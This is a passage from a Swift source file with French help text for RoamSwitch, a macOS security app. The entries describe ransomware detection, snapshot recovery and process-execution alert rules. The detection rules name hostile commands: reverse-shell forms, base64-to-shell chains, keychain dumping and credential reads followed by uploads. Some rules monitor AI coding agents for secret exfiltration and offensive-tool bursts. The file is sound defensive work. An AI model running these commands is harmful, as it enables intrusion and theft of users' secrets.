                • Détection générique (analyse d'entropie, Pro) : elle repère aussi un chiffrement qui ne touche aucun fichier leurre, d'après le contenu de ce qui est écrit dans `Documents`, `Desktop`, `Downloads` et `Pictures`. Un fichier compte si son entropie de Shannon sur l'ensemble du fichier est de 7,92 ou plus, et 20 fichiers de ce type en 5 secondes sont traités comme une rafale de chiffrement de masse. Pour repérer le chiffrement du seul début d'un fichier, ou d'un bloc de 4 Kio ou plus sur deux, elle examine aussi chaque fenêtre de 4 Kio : un fichier de 16 Kio ou plus avec au moins deux fenêtres à 7,9 ou plus compte également. Les fichiers qui gardent l'en-tête d'un format compressé (ZIP, PDF, JPEG, etc.) sont ignorés. La vérification par fenêtres ne s'applique pas aux produits de compilation (`.o`, `.a`, `.rlib`, `.rmeta`, `.so`, `.dylib`, `.class`, `.pyc`, `.wasm`, etc.) ni à ce qui se trouve sous un dossier `target`. Pour les blocs plus petits, elle découpe aussi les 256 premiers Kio d'un fichier en fenêtres de 256 octets : un fichier de 16 Kio ou plus compte lorsqu'au moins huit blocs de fenêtres d'aspect aléatoire (7,0 ou plus) représentent 5 à 30 % des fenêtres et reviennent à une même distance de quatre fenêtres ou plus, par exemple 256 octets tous les 2 Kio. Un fichier dont les fenêtres d'aspect aléatoire ne forment qu'une seule plage, comme des données compressées dans un PDF ou une base de données, ne compte pas. Le chiffrement de blocs de 16 octets seulement n'est vu par aucune des deux vérifications. Pour désactiver les deux vérifications par fenêtres et garder celle du fichier entier, exécutez `defaults write com.tetsuharu.RoamSwitch RoamSwitch.RansomwareEntropyWindowRule -bool false`. Mesuré : aucune détection supplémentaire sur 3 531 fichiers réels de ces dossiers. En simulant le chiffrement du seul début et d'un bloc sur deux (4 Kio ou plus) sur 150 fichiers réels, la valeur sur l'ensemble du fichier en a détecté 0 à 35 %, la vérification par fenêtres 100 %. La vérification de 256 octets n'a eu aucune détection sur 1 026 286 fichiers ordinaires d'un Mac (apps, bibliothèques, caches, Homebrew, dossiers de développement) et a détecté 150 fichiers réels sur 150 dans une simulation remplaçant 256 octets tous les 2 Kio par des octets aléatoires. Quand RoamSwitch affiche ensuite « Un réglage de détection a été modifié en dehors de l’app », appuyez sur « Utiliser la modification » ; d’ici là, la valeur précédente reste en vigueur.
                • Comportement de la détection générique : les règles anti-rançongiciel (comme la détection par entropie) ne mettent un processus en pause que lorsque le processus qui écrit ou l'un de ses parents exécute un nouveau code qu'aucun paquet n'a installé (placé depuis moins d'un jour dans un dossier temporaire, Téléchargements, le dossier partagé, un volume externe ou un cache). Elles mettent alors en pause le processus qui exécute ce code, ce qu'il a lancé et le shell interactif au-dessus ; la pause dure jusqu'à ce qu'une personne reprenne ou arrête le processus. Sinon, elles n'arrêtent aucun processus : elles coupent le réseau (Air-Gap) et envoient une notification ; pour certains schémas, elles ne font qu'enregistrer, sans couper le réseau. La détection par fichiers leurres met en pause le processus écrivant s'il a pu être identifié.
                • Sans l'accès complet au disque : si RoamSwitch ne peut pas lire ce qui a été écrit, il ne peut pas confirmer qu'une rafale de réécritures est un chiffrement. Il consigne alors la rafale (`record_only_content_unread` dans `get_incident_timeline`) et envoie une notification par jour ; il n'utilise ni l'Air-Gap ni la mise en pause du processus, quel que soit le profil des écrivains. Pour faire vérifier le contenu, activez RoamSwitch dans Réglages Système → Confidentialité et sécurité → Accès complet au disque.
                • Par défaut : activé automatiquement lors de la première activation de Pro. Historique des incidents via l'outil MCP `get_canary_status`. Testez sans risque avec « Simulation de défense contre les rançongiciels (Test) » dans le menu.
                • Combien ont été placés : l’élément de menu affiche « placés N/M ». Quand aucun n’a pu être placé, il reçoit ⚠️ et la raison. Les honeytokens d’identifiants fonctionnent de même et comptent les raisons de l’omission (un vrai fichier est déjà là, un lien symbolique gêne, l’écriture a échoué) dans `placement` de `get_honeytoken_status`.
                """,
                recommendation: "Gardez cette fonction activée pour protéger les données importantes des rançongiciels inconnus, et ne supprimez pas les fichiers leurres cachés."
            ),
            LocalizedEntry(
                id: "feat_ransomware_recovery",
                title: "Récupération après ransomware (extraction de fichiers depuis un instantané préventif)",
                summary: "Pour revenir à l'état d'avant tout chiffrement, RoamSwitch crée régulièrement des instantanés locaux APFS et vous permet d'extraire seulement les fichiers nécessaires vers un autre emplacement. Vos fichiers actuels ne sont jamais écrasés.",
                details: """
                • Instantanés préventifs : créés par défaut toutes les 6 heures (désactivé / 1 / 3 / 6 / 12 / 24 heures), indépendamment de toute détection. Un instantané pris après une détection peut déjà contenir des fichiers chiffrés.
                • Instantanés de détection : également créés quand la garde des leurres se déclenche, mais ils peuvent contenir des fichiers chiffrés et ne sont pas recommandés comme source de récupération.
                • Mode de conservation : tant qu'un instantané de détection est le plus récent (jusqu'à 7 jours), les nouveaux instantanés préventifs et le nettoyage des anciens sont suspendus, afin que la dernière génération d'avant le chiffrement ne soit pas évincée.
                • Extraction : via « Récupération après ransomware… » dans le menu, les fichiers ou dossiers de l'instantané recommandé (le plus récent instantané préventif encore présent) sont copiés vers `~/RoamSwitch-Recovered/<ID de l'instantané>/`. Les fichiers existants ne sont jamais écrasés et aucune restauration complète du volume n'est proposée. La récupération est toujours manuelle.
                • Copies prises juste avant une écriture (coffre) : lorsque le coffre est activé, le contenu d'origine des fichiers des dossiers protégés (Documents, Bureau, Images, Téléchargements) est copié dans le coffre juste avant chaque réécriture ou suppression. Quand l'espace libre diminue pendant une attaque, macOS peut supprimer les instantanés locaux (mesuré dans une VM : environ 41 secondes après le début d'une réécriture plus grande que l'espace libre). Pour récupérer des fichiers, sortez-les donc d'abord des copies en haut de la fenêtre « Récupération après ransomware… » vers `~/RoamSwitch-Recovered/vault/`, puis sortez d'un instantané les fichiers que les copies ne couvrent pas. Les instantanés ne sont qu'un complément.
                • Limites : macOS peut supprimer lui-même les instantanés locaux après environ 24 heures (plus tôt si l'espace libre est faible) ; une génération disparue est inutilisable. L'extraction exige que RoamSwitch soit autorisé dans Accès complet au disque (pas la création).
                • MCP : l'outil en lecture seule `get_ransomware_recovery_snapshots` affiche la liste et la recommandation (il ne peut rien restaurer).
                • Pro: Cette fenêtre (liste et extraction de fichiers) et l'outil MCP sont des fonctions Pro. La création des instantanés fonctionne aussi sans Pro.
                • Quand la création d’un instantané échoue (`tmutil localsnapshot` échoue), la raison figure dans la fenêtre « Récupération après rançongiciel… » et dans lastSnapshotError de `get_ransomware_recovery_snapshots`. Après trois échecs de suite, une notification est envoyée. Elle disparaît après un succès.
                """,
                recommendation: "Gardez les instantanés préventifs activés. En cas de dégât, coupez d'abord le réseau, puis extrayez les fichiers de l'instantané préventif recommandé, pas de celui de détection."
            ),
            LocalizedEntry(
                id: "feat_runtime_threat_containment",
                title: "Déconnexion réseau automatique lors d'une détection de malware par XProtect (Pro)",
                summary: "Dès l'instant où XProtect, intégré à macOS, détecte ou supprime réellement un malware, le réseau est coupé par un Air-Gap d'urgence. La coupure n'a lieu que lorsque l'extension Endpoint Security de RoamSwitch reçoit l'événement de détection ou de suppression d'XProtect. Un blocage Gatekeeper d'une app non signée ne coupe pas le réseau et n'est pas notifié (il reste dans l'historique des notifications).",
                details: """
                • Source du signal : l'événement de détection ou de suppression d'XProtect, reçu par l'extension Endpoint Security de RoamSwitch (un événement structuré avec le nom du malware, le chemin, la version des signatures et un identifiant d'incident). Un événement sans nom de malware ne coupe pas le réseau. Un incident le coupe une fois.
                • Si l'extension ne tourne pas (avant l'approbation, macOS antérieur à 13) : le réseau n'est pas coupé. En secours, un abonnement `/usr/bin/log stream` lit le journal des décisions de Gatekeeper, et une ligne de verdict d'XProtect (avec un nom de malware et un fichier) déclenche une notification de gravité élevée indiquant ce nom et ce fichier. Une seule ligne de journal ne coupe jamais le réseau. Si l'extension tourne, une ligne de journal attend 60 secondes et, si aucun événement n'arrive, déclenche la même notification.
                • Déclenchement : seul l'événement ci-dessus engage le confinement Air-Gap (y compris la désactivation du Wi-Fi), quel que soit le niveau de confiance du réseau.
                • Différence avec Gatekeeper : les événements Gatekeeper quotidiens, comme le blocage d'une compilation non signée créée par un développeur lui-même, ne sont pas notifiés et restent seulement dans l'historique des notifications.
                • Cohérence : partage la même logique de classification que l'Audit des journaux de sécurité Mac manuel.
                • Il s'agit d'un confinement immédiat après détection, et non d'un blocage avant exécution.
                • Par défaut : activé automatiquement lors de la première activation de Pro (avec un avis unique indiquant que la coupure automatique est activée). État disponible via l'outil MCP `get_runtime_threat_status` ; testez avec « Simulation de l'Air-Gap lié à la détection de malware (test) ». L'extension Endpoint Security utilisée doit être approuvée dans Réglages Système.
                """,
                recommendation: "Gardez cette fonction activée comme défense automatique liée au propre moteur anti-malware d'Apple. Exécuter fréquemment vos propres apps non signées ne la déclenchera pas, car un simple blocage Gatekeeper ne coupe jamais le réseau."
            ),
            LocalizedEntry(
                id: "feat_clickfix_guard",
                title: "Protection ClickFix — blocage automatique en cas de commandes Terminal suspectes (Pro, désactivé par défaut)",
                summary: "Détecte, dans l'historique du shell, la technique ClickFix par laquelle une fausse page de vérification ou d'erreur vous incite à coller et exécuter vous-même une commande, et coupe le réseau pour stopper une attaque en plusieurs étapes en cours.",
                details: """
                • Surveillé : uniquement les lignes nouvellement ajoutées à `~/.zsh_history` et `~/.bash_history` (l'historique existant est ignoré).
                • Motifs : (1) les lignes de shell inversé connues (partagées avec la vérification de signature statique), et (2) une double indirection qui envoie un contenu décodé en Base64 directement dans un shell ou `osascript`. Un simple `curl ... | bash`, comme utilisé par des installateurs légitimes tels que Homebrew, n'est délibérément pas signalé.
                • Réponse : confinement Air-Gap (le Wi-Fi n'est pas désactivé), rétabli automatiquement en 10 minutes maximum. La notification recommande de vérifier votre trousseau, les mots de passe enregistrés dans le navigateur et vos portefeuilles de cryptomonnaies.
                • Exception pour installateur connu : si l'URL de la commande correspond à un installateur officiel connu (rustup, Docker, Homebrew, uv/astral, deno, bun ou nvm), une alerte simplement informative (ℹ️) est envoyée au lieu de couper le réseau, pour qu'une installation habituelle d'un développeur ne déclenche pas l'Air-Gap par erreur.
                • Pourquoi après coup : au moment où une ligne apparaît dans l'historique, la commande a déjà été exécutée, mais couper le réseau immédiatement peut encore arrêter un téléchargement de deuxième étape, une connexion de shell inversé active, ou une exfiltration d'identifiants en cours.
                • Pourquoi Gatekeeper ne peut pas l'empêcher : c'est votre propre shell légitime qui exécute exactement ce que vous avez tapé, donc rien dans le processus lui-même ne semble inhabituel.
                • Complément : la protection du presse-papiers (feat_secret_leak_auditor) intercepte la commande dès la copie, couvrant les collages dans l'Éditeur de scripts, Spotlight, et ailleurs qu'au Terminal.
                • Désactivé par défaut : une coupure réseau automatique déclenchée par une heuristique relativement récente, donc optionnelle.
                • Quand la détection a lieu : avec les réglages par défaut de zsh, une commande n’est écrite dans le fichier d’historique qu’à la fermeture du shell ; elle n’est donc détectée qu’à la fermeture de l’onglet Terminal (mesuré ; le fichier par session `~/.zsh_sessions/*.historynew` que Terminal met en place reste lui aussi vide tant que le shell tourne). Ajouter `setopt INC_APPEND_HISTORY` à `~/.zshrc` permet de détecter juste après l’exécution. Cette limite figure dans la boîte d’activation, sur l’élément de menu et dans les remarques de `get_guard_status`.
                • Vérification avant le collage et réglage d’écriture immédiate : activée, elle vérifie aussi ce que vous copiez (elle ne suit que le compteur de modifications du presse-papiers et lit le texte quand il change ; le texte n’est pas conservé et une notification ne contient que le nom de la règle et les premiers caractères). Si le texte peut être une commande dangereuse, vous êtes prévenu avant de coller, et le bouton « Vider le presse-papiers » de la notification le vide. Rien n’est vidé ni isolé automatiquement, car la commande n’a pas encore été exécutée. À partir de macOS 15.4, une app a besoin d’une autorisation pour lire le presse-papiers ; sans elle rien n’est lu et l’état indique « La vérification du presse-papiers n’est pas autorisée ». Pour le retard de l’historique, l’élément de menu « Ajouter à ~/.zshrc le réglage d’écriture immédiate de l’historique… » ajoute `setopt INC_APPEND_HISTORY` avec votre accord (il montre la ligne et le fichier, copie ~/.zshrc vers ~/.zshrc.roamswitch-backup avant d’écrire, et peut être annulé).
                """,
                recommendation: "Envisagez d'activer cette fonction si vous craignez d'être piégé par de fausses pages d'erreur ou des vérifications pour exécuter des commandes."
            ),
            LocalizedEntry(
                id: "feat_exec_recorder",
                title: "Journal d'exécution des processus (eslogger, notification seule, Pro, désactivé par défaut)",
                summary: "Enregistre les programmes qui démarrent sur ce Mac grâce à l'extension Endpoint Security de RoamSwitch (ou, si elle n'est pas utilisable, à /usr/bin/eslogger d'Apple ; macOS 13+) et vous avertit lorsqu'un lancement correspond à une combinaison suspecte. Il ne bloque jamais une exécution et ne coupe jamais le réseau ; le journal reste sur ce Mac.",
                details: """
                • Fonctionnement : l'assistant privilégié analyse les lignes (JSON) des lancements de processus. Elles viennent de l'une de deux sources, une seule fonctionnant à la fois. Tant que l'extension Endpoint Security de RoamSwitch (RoamSwitchESClient) fait tourner son client (l'extension est approuvée et dispose de l'Accès complet au disque), l'assistant lit les lignes qu'elle écrit, dans la forme d'eslogger. Sinon, il lance l'eslogger de macOS (`/usr/bin/eslogger exec fork exit`) comme processus enfant et lit sa sortie. Il vérifie l'état toutes les cinq secondes et bascule seul. Dans les deux cas, il s'agit d'une observation a posteriori, pas d'un blocage avant exécution (c'est une autre fonction).
                • Enregistrement des processus qui ouvrent des fichiers (facultatif, désactivé par défaut, option de cet enregistreur) : la notification nomme le processus qui a lu un fichier d'identifiants leurre ou écrit dans le fichier de réglages d'un agent d'IA ou dans un emplacement de démarrage automatique (PID, parent, commande, signature). L'assistant lance pour cela deux eslogger de plus, un pour `open` et un pour `create rename unlink clone copyfile truncate`. eslogger ne peut pas filtrer par chemin et `open` signale tous les fichiers ouverts par le Mac ; l'assistant se contente donc de chercher les chemins surveillés dans chaque ligne, transmet les rares lignes qui correspondent à l'analyseur isolé dans un bac à sable et écarte aussitôt le reste. Ne sont conservés, en mémoire pendant environ trois minutes, que les événements touchant les fichiers surveillés ; rien n'est écrit sur le disque ni envoyé. Cela consomme du CPU : celui de `open` a utilisé environ 5 % d'un cœur lors de la mesure en usage normal ; celui des créations, renommages et suppressions reçoit bien moins d'événements et ajoute très peu de charge. L'assistant mesure chacun séparément et, si la moyenne sur cinq minutes de l'un reste au-dessus de sa limite, n'arrête que celui-là pendant 15 minutes, puis 1 heure, puis 6 heures. La limite est de 12 % d'un cœur pour `open` (modifiable dans la fenêtre « Journal d'exécution des processus ») et de 3 % pour l'autre. L'état et la charge mesurée s'affichent dans la fenêtre « Journal d'exécution des processus ». L'autorisation d'Accès complet au disque est la même que pour cet enregistreur. Quand le processus ne peut pas être nommé, la notification en donne la raison (désactivé, en pause pour cause de charge, pas encore démarré, à l'arrêt). Tant que l'extension fonctionne, le côté écriture et le côté `open` sont décidés séparément et lisent chacun auprès du client de l'extension, qui ne transmet que les événements des chemins à surveiller (une règle qui cherche un nom ne s'applique à `open` que sous les dossiers personnels, /Volumes et /private/tmp). La limite est mesurée sur le temps CPU que l'extension consacre à cet enregistrement (le coût côté noyau n'est pas inclus).
                • Prérequis : macOS 13 ou ultérieur et RoamSwitch autorisé dans Accès complet au disque. Sans lui, la fenêtre affiche « Enregistrement des exécutions indisponible : autorisez RoamSwitch dans Accès complet au disque (s'il n'apparaît pas, ajoutez /Applications/RoamSwitch.app avec « + ») » (ou qu'eslogger est introuvable) et rien d'autre n'est fait ; il n'y a pas de repli sur un sondage permanent. Les événements antérieurs à l'activation ou au démarrage de l'assistant ne sont pas enregistrés. La voie de l'extension demande deux choses et ne fonctionne que si les deux sont en place : (1) dans Réglages Système → Général → Ouverture et extensions, activer « RoamSwitchESClient » sous « Extensions de sécurité de point de terminaison » (mot de passe d'administrateur requis ; après l'approbation seule, l'Accès complet au disque manque encore) ; (2) dans Réglages Système → Confidentialité et sécurité → Accès complet au disque, activer « com.tetsuharu.RoamSwitch.ESClient.systemextension » (la ligne propre à l'extension, qui apparaît d'elle-même dans la liste après l'approbation ; mot de passe d'administrateur requis, le fonctionnement démarre environ une minute après l'activation) ; par eslogger, c'est RoamSwitch (la ligne de l'app) qu'il faut autoriser. Tant que l'extension n'est pas utilisable, l'enregistrement passe par eslogger et la fenêtre en donne la raison.
                • Règles de corrélation (notification seule, silencieuses par défaut, chacune avec un ID stable et une technique MITRE ATT&CK) : shell ou interpréteur de scripts lancé directement par un navigateur, Office ou une application de messagerie (exec.shell_from_app, T1059) ; binaire non signé ou à signature ad hoc exécuté depuis /tmp, /private/var/tmp, le dossier temporaire sous /var/folders, /Users/Shared ou portant l'attribut de quarantaine (exec.untrusted_location, T1204.002) ; commande `sh -c` qui transmet curl/wget à un shell avec un élément aggravant (URL à IP brute, base64, eval, vérification TLS désactivée ou navigateur parent) (exec.pipe_to_shell, T1059.004) ; `osascript -e` combinant do shell script et base64/eval (exec.osascript_obfuscated, T1059.002) ; `xattr -d com.apple.quarantine` suivi de l'exécution de ce fichier dans les 15 minutes (exec.quarantine_stripped_then_exec, T1553.001) ; binaire non signé ou ad hoc démarré par launchd depuis un LaunchAgent/LaunchDaemon écrit au cours des dernières 24 heures (exec.launchd_untrusted_binary, T1543.001/.004) ; `security find-generic-password -w` ou `dump-keychain` sous un ancêtre qui n'est pas un shell ni signé par Apple (exec.keychain_access, T1555.001) ; un interpréteur nu autre que osascript exécutant une ligne `-c`/`-e`/`-Command` combinant base64/eval avec un téléchargement ou un appel de type exec (exec.interpreter_inline_obfuscated, T1059) ; un binaire non signé par Apple exécuté avec DYLD_INSERT_LIBRARIES défini (exec.dyld_insert_libraries, T1574.006) ; `tmutil deletelocalsnapshots`/`thinlocalsnapshots` exécuté par autre chose que RoamSwitch lui-même ou un processus Apple (exec.ransomware_recovery_tampering, T1490); une ligne de commande qui désigne directement un faux fichier d'identifiants posé par RoamSwitch (comme ~/.aws/credentials ou ~/.env.backup, reconnu par le marqueur qu'il contient ; les vrais fichiers ne correspondent jamais, et les lectures via une bibliothèque relèvent de la surveillance des honeytokens) (exec.honeytoken_path, T1552.001). Deux autres règles visent les outils d'attaque pilotés par des scripts ou des agents d'IA (comme le backend HexStrike AI) : un processus qui recherche avec which/type 8 outils de test d'intrusion distincts ou plus en 30 secondes (exec.offensive_tool_inventory, T1595), et un environnement d'exécution de scripts ou un agent de codage IA qui lance 3 outils distincts de ce type ou plus en 2 minutes (exec.offensive_tool_burst, T1595). Une personne qui saisit les mêmes commandes dans un terminal n'est pas signalée. Un simple `curl | sh` saisi dans Terminal n'est volontairement pas signalé. Un reverse shell ou bind shell écrit dans une ligne de commande `sh -c`, ou dans un nc, ncat ou socat lancé directement, est aussi signalé (exec.reverse_shell_argv, T1059.004) : une redirection /dev/tcp ou /dev/udp qui transporte un shell, un tube mkfifo relié à nc, telnet, openssl s_client ou ssh, `nc -e <shell>`, socat avec exec:<shell>, ou openssl s_client redirigé vers un shell. Un simple test de port comme `echo > /dev/tcp/host/22` et un texte qui ne fait que mentionner ces commandes ne sont pas signalés.
                • Shell lancé par un compte de service (exec.shell_from_service, T1505.003) : une notification est envoyée lorsqu'un processus de service web ou applicatif (httpd, nginx, php-fpm, java, tomcat, gunicorn, uwsgi, node et similaires), exécuté sous un compte de service (`_www` pour l'Apache fourni avec macOS, `www` pour MacPorts, etc.), lance directement un shell (sh, bash, zsh, etc.) ou une commande d'une ligne python, perl, ruby ou node (-c / -e). C'est la forme d'un web shell qui exécute une commande. Le compte et le processus de service doivent tous deux correspondre : un serveur de développement lancé sous votre propre compte, apachectl, brew services et cron ne déclenchent donc rien. Pour ajouter des comptes, exécutez `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.ServiceUsers "nom,nom"`, puis redémarrez l'app ou désactivez puis réactivez le journal d'exécution des processus (le réglage ne fait qu'ajouter à la liste ; `_www` reste). Les comptes de base de données comme `_mysql` et `_postgres` ne font pas partie de la liste intégrée, car une base de données lance elle-même des shells (archive_command, par exemple). Un web shell qui exécute du code dans le processus du serveur web sans lancer de programme n'est pas vu. Quand RoamSwitch affiche ensuite « Un réglage de détection a été modifié en dehors de l’app », appuyez sur « Utiliser la modification » ; d’ici là, la valeur précédente reste en vigueur.
                • Données quittant le Mac sous un agent de code IA (exec.agent_sensitive_send et exec.agent_sensitive_then_send, T1048) : une notification est envoyée lorsqu'un programme de transfert lancé sous un agent de code IA (claude, codex, gemini, opencode, aider, goose, cursor-agent, openclaw, qwen, crush) envoie un fichier qui ne doit pas quitter le Mac (clés SSH et cloud, fichiers .env, fichiers de connexion de l'agent lui-même, données du navigateur, historique du shell ; .env.example, les clés publiques et les fichiers .pem ne comptent pas), ou contient un argument qui ressemble à un secret. Les programmes sont curl et wget avec un corps ou un envoi, scp, sftp, rsync, rclone, s3cmd, mc, aws s3 cp/mv/sync vers s3:// et aws s3api put-object, gsutil et gcloud storage vers gs://, az storage blob upload, nc, ncat, socat, telnet et ftp. L'envoi d'un fichier est de gravité élevée (bannière) ; une valeur ressemblant à un secret seule est de gravité moyenne (journal uniquement). La seconde règle (moyenne) se déclenche lorsqu'une commande sous le même agent a lu un tel fichier et qu'un envoi suit dans les 5 minutes, même si l'envoi ne nomme aucun fichier (cat ~/.aws/credentials, puis curl -d @-). Un en-tête Authorization n'est pas compté comme une fuite et un simple curl GET n'est pas un envoi. Limites : seules les commandes que l'agent lance comme processus sont vues. Les lectures de fichiers de l'agent lui-même, ce qu'il envoie à son fournisseur de modèle, git push et les environnements de script qui ouvrent leur propre socket (python -c, node -e) ne sont pas vus ; des arguments fractionnés ou encodés peuvent passer entre les mailles ; un agent dont le nom de processus est node n'est pas reconnu. Notification seulement : le réseau n'est jamais isolé.
                • Un tunnel ssh sans terminal (exec.ssh_remote_forward, T1572) : notifié avec une gravité moyenne (cette règle affiche une bannière même en moyenne ; elle ne déclenche jamais d'Air-Gap ni de blocage de port) quand ssh demande une redirection distante (-R, RemoteForward) ou dynamique (-D, DynamicForward) et que le processus n'a pas de terminal (macOS ne lui signale aucun terminal de contrôle) ou a été lancé par launchd. Une redirection distante ouvre à quelqu'un de l'extérieur un chemin vers ce Mac, ou vers le réseau derrière lui, par la connexion que le Mac a lui-même ouverte. Un pare-feu qui n'arrête que les connexions entrantes ne le voit pas. Le même ssh -R tapé dans Terminal a un terminal et n'est pas notifié. Les redirections locales (-L) ne sont pas couvertes. Limites : les tunnels qui ne sont pas ssh (chisel, frp, ngrok, etc.) et un RemoteForward écrit seulement dans ~/.ssh/config (absent de la ligne de commande) ne sont pas vus par cette règle. Un -R demandé par une personne connectée à ce Mac par SSH ne lance aucun programme ici, donc cette règle ne le voit pas ; la Garde d'anomalies de ports (Pro) le signale par l'écoute qu'ouvre le processus de la session (sshd-session), y compris sur 127.0.0.1.
                • La même opération répétée sous un agent IA (exec.agent_repeat, T1059 ; sur option, désactivé par défaut) : une notification de gravité moyenne est envoyée lorsque le même type d'opération s'exécute de nombreuses fois en peu de temps sous un agent de codage IA. Seuls ssh, sudo ou doas, curl ou wget vers un autre hôte, la lecture d'un fichier d'identifiants et git push sont comptés ; la même opération signifie le même programme et les mêmes arguments, la casse, les espaces et les chiffres étant ramenés à une forme commune (`ssh web01` et `ssh web02` n'en font qu'une). Ce qui est compté, c'est la même opération, pas un échec : on ne regarde pas si chaque exécution a fonctionné. Pour l'activer, exécutez `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.AgentRepeat -bool true` ; le nombre (3 à 1000, 6 par défaut) est `RoamSwitch.ExecRule.AgentRepeatCount` et la fenêtre en secondes (30 à 86400, 600 par défaut) est `RoamSwitch.ExecRule.AgentRepeatWindowSecs`. Redémarrez ensuite l'app, ou désactivez puis réactivez le journal d'exécution des processus. Les boucles ordinaires comme des tests ou des compilations répétés ne sont pas comptées, mais un déploiement sur plusieurs hôtes ou une boucle d'attente d'une tâche distante est la même opération par les chiffres et notifie. Notification seule ; rien n'est contenu. Quand RoamSwitch affiche ensuite « Un réglage de détection a été modifié en dehors de l’app », appuyez sur « Utiliser la modification » ; d’ici là, la valeur précédente reste en vigueur.
                • Un programme qui n'est pas d'Apple s'exécute sous le nom ou l'identifiant de signature d'un programme Apple (exec.name_masquerade, T1036) : notifié lorsque l'identifiant de signature commence par com.apple. alors que le programme n'est ni un binaire de plateforme Apple ni signé par l'équipe d'Apple, ou lorsqu'un fichier nommé comme un processus système (launchd, WindowServer, ...) s'exécute hors des emplacements du système (high s'il est non signé ou signé ad hoc, sinon medium). Aucun jugement dans les dossiers système, /Applications, /usr/local et /opt/homebrew.
                • Répétitions : une détection avec la même règle, le même programme et le même parent n'est pas notifiée de nouveau pendant cinq minutes après la première. Elle reste enregistrée et entre dans la chronologie des incidents avec la mention « (répétition de la même détection en moins de 5 minutes ; non notifiée) ». Jusqu'à 20 répétitions de la même détection sont gardées pendant ces cinq minutes.
                • Alertes : une notification (Pro) et une entrée dans la chronologie des incidents (source execRecorder, action « notification seule »). Une alerte ne déclenche jamais d'air-gap ni aucun autre isolement d'elle-même.
                • Stockage : JSON Lines segmenté dans /Library/Application Support/RoamSwitch/exec_log (lisible uniquement par root : 0700/0600, car les lignes de commande peuvent contenir des secrets ; l’app, la visionneuse et le serveur MCP lisent uniquement via le helper privilégié), 200 Mo / 14 jours par défaut (modifiable ; les 72 dernières heures sont conservées jusqu’à 4 fois la taille tant que le disque a plus de 5 % et 1 Go libres), rotation résistante aux plantages. Les segments sont chaînés par hachage afin de détecter les segments supprimés, modifiés ou tronqués (« Vérifier la chaîne ») ; cela révèle les altérations sans les empêcher. Les variables d'environnement ne sont jamais enregistrées, mais les arguments de ligne de commande peuvent contenir des secrets.
                • Maîtrise de la charge : file bornée qui abandonne les lignes les plus anciennes en cas de surcharge (comptées et affichées), redémarrages avec attente exponentielle ; la désactivation arrête complètement eslogger.
                • La liste des outils d'attaque d'exec.offensive_tool_inventory et d'exec.offensive_tool_burst inclut désormais chisel, ligolo, ligolo-ng, suo5, stowaway, iox, venom, mimikatz, certipy, rubeus, kerbrute, bloodhound, sharphound, sliver, havoc, godzilla, behinder, antsword, weevely, fscan, gogo, ehole, oneforall, ksubdomain, dnsx, subzy, tlsx, cdncheck et les outils impacket. frp, nps, ngrok et ssh sont volontairement absents, car ils servent au quotidien. exec.offensive_tool_burst couvre désormais aussi les programmes dont l'exécutable se trouve sous /Users, /tmp, /private/tmp, /var/folders et des emplacements similaires (agents écrits en Go ou en Rust qui lancent eux-mêmes les outils). Un programme lancé depuis un terminal, ssh ou login reste exclu.
                • Consultation et export : menu → Protection contre les malwares → « Journal d'exécution des processus… » (recherche, arborescence des processus, export en JSON Lines). Outils MCP `search_exec_events` et `get_process_tree` (Pro, lecture seule). Sécurité de la sortie : les chemins, arguments et identifiants de signature des processus sont contrôlés par l'attaquant ; les outils suppriment donc les caractères de contrôle, limitent chaque chaîne à 300 caractères, masquent en **** les formats de secrets connus et les valeurs des options au nom secret, et ajoutent après le JSON un second bloc de texte les signalant comme données externes non fiables. Le texte de recherche (`query`) n'est lui aussi comparé qu'à la ligne de commande déjà masquée (une valeur masquée ne peut jamais être retrouvée par la recherche), doit comporter au moins 3 caractères, et les recherches textuelles sont limitées en fréquence par session ; on ne peut donc pas deviner un secret caractère par caractère. La visionneuse de l'application recherche quant à elle dans votre propre journal en texte intégral.
                """,
                recommendation: "Activez-le si vous voulez un historique des exécutions pour analyser les incidents, en autorisant d'abord RoamSwitch dans Accès complet au disque. Considérez les alertes comme des pistes à vérifier dans le journal, pas comme la preuve d'une compromission."
            ),
            LocalizedEntry(
                id: "feat_persistence_monitor_guard",
                title: "Surveiller les nouveaux enregistrements de démarrage automatique (LaunchAgent / LaunchDaemon) (Pro)",
                summary: "Surveille en temps réel les nouveaux enregistrements de LaunchAgent / LaunchDaemon et vous avertit lorsque l'un d'eux lance directement un shell ou un interpréteur de script, ou enregistre un exécutable dont la signature est invalide. Elle vous prévient aussi lorsqu'une ligne suspecte apparaît à un endroit qui s'exécute de lui-même, comme un fichier de démarrage du shell.",
                details: """
                • Surveillé : `~/Library/LaunchAgents`, `/Library/LaunchAgents` et `/Library/LaunchDaemons` via FSEvents (anti-rebond d'environ 1,5 seconde).
                • Jugement : les voleurs d'informations récents assurent leur persistance en faisant exécuter par un `/bin/bash` ou `/usr/bin/osascript` valablement signé par Apple un script caché en Base64. Comme la signature de l'interpréteur lui-même est valide, tout enregistrement lançant un interpréteur nu est traité comme suspect quelle que soit la signature, et ses arguments de script passent aussi par la vérification de signature statique. Les exécutables non signés ou avec une signature invalide sont également signalés. Les enveloppes de Homebrew services sont exemptées.
                • Détection uniquement : sans autorisation EndpointSecurity, l'écriture du plist ne peut pas être empêchée. Elle est jugée et signalée dans les 1,5 seconde environ après son écriture.
                • Également surveillés (endroits qui s'exécutent d'eux-mêmes) : fichiers de démarrage du shell (`~/.zshrc`, `~/.zshenv`, `~/.zprofile`, `~/.zlogin`, `~/.zlogout`, `~/.bashrc`, `~/.bash_profile`, `~/.bash_login`, `~/.profile`, `~/.bash_logout`, `~/.config/fish/config.fish`, `~/.config/fish/conf.d/*.fish`, `/etc/zshrc`, `/etc/zshenv`, `/etc/zprofile`, `/etc/zlogin`, `/etc/profile`, `/etc/bashrc`), `~/.ssh/rc` et `/etc/ssh/sshrc`, scripts périodiques (`/etc/periodic/{daily,weekly,monthly}`, `/usr/local/etc/periodic/*`, `/etc/{daily,weekly,monthly}.local` ; uniquement s'ils existent), dossiers où sont rangés les hooks git (`~/.git-templates/hooks`, `~/.config/git/hooks`, les `.git/hooks` des copies de travail jusqu'à quatre niveaux sous le dossier personnel (400 au plus) et le dossier que désigne `core.hooksPath` ; seulement les hooks exécutables, jamais `*.sample` ; rien n'est cherché dans Desktop, Documents, Downloads ni Library, sauf dans les dossiers de projet que vous avez enregistrés ; un sous-module ou un worktree lié, dont `.git` est un fichier, est suivi jusqu'au vrai dossier git (`.git/modules/<nom>/hooks`, ou le `.git/hooks` du dépôt principal que 